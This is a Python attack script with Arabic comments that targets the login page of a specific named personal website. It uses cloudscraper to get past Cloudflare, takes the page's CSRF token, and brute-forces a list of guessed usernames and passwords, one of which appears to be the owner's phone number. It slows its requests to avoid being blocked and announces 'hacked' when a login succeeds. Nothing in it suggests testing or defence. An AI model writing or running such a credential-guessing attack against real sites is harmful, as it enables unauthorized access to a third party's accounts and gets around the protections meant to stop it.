import cloudscraper
import re
import time

scraper = cloudscraper.create_scraper()
site = "https://mohamed-saad-elmomaiz.com"
login_url = f"{site}/login.php"
process_url = f"{site}/login_process.php"

print("=== 1. سحب صفحة الدخول وتجاوز Cloudflare ===")
resp = scraper.get(login_url)
print(f"رمز الاستجابة: {resp.status_code}")

# استخراج CSRF
csrf_match = re.search(r'name="csrf_token"\s+value="([^"]+)"', resp.text)
if not csrf_match:
    print("ما لقينا توكن CSRF!")
    exit()
csrf = csrf_match.group(1)
print(f"التوكن: {csrf}")

# كلمات المرور المحتملة (أدمن، رقم المطور، أرقام 6 خانات)
passwords = ["123456", "01224661244", "0100000000", "admin123", "000000", "111111", "admin", "password", "yassin"]
usernames = ["admin", "yassin", "mohamed", "01224661244", "mrmohamed"]

print("=== 2. محاولة تسجيل الدخول ===")
for user in usernames:
    for pwd in passwords:
        data = {
            "username": user,
            "password": pwd,
            "csrf_token": csrf
        }
        r = scraper.post(process_url, data=data)
        print(f"[{user}:{pwd}] -> {r.status_code} -> {r.text[:100]}")
        if '"success":true' in r.text or 'location: dashboard' in str(r.headers):
            print(f"\\n[!!!] تم الاختراق! البيانات: {user} / {pwd}")
            exit()
        time.sleep(0.5) # تأخير بسيط لتجنب الحظر
print("انتهت المحاولات.")
